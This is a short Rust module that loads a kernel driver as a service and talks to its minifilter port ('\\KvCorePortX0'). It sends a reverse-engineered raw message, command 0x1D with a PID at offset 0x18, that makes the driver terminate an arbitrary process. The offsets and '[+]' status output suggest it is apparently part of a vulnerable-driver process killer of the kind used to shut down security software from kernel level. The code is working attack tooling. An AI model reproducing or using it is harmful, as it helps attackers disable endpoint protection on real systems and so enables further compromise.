// kvcore.rs
use crate::filterport::FilterPortClient;
use std::io;
use std::path::Path;

const PORT_NAME: &str = "\\KvCorePortX0";
const CMD_KILL_PROCESS: u32 = 0x1D;
const MSG_SIZE: usize = 0x68;

pub struct KvCoreClient {
    inner: FilterPortClient,
}

impl KvCoreClient {
    pub fn new(service_name: &str, driver_path: impl AsRef<Path>) -> io::Result<Self> {
        let inner = FilterPortClient::new(service_name, driver_path, "320000", PORT_NAME)?;
        Ok(Self { inner })
    }

    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        let mut buf = [0u8; MSG_SIZE];

        // command at offset 0
        buf[0..4].copy_from_slice(&CMD_KILL_PROCESS.to_le_bytes());

        // pid at offset 0x18
        buf[0x18..0x1C].copy_from_slice(&target_pid.to_le_bytes());

        self.inner.send_raw(&buf)?;
        println!("[+] Process {} terminated", target_pid);
        Ok(())
    }

    #[allow(dead_code)]
    pub fn uninstall(&mut self) -> io::Result<()> {
        self.inner.uninstall().map_err(io::Error::from)
    }
}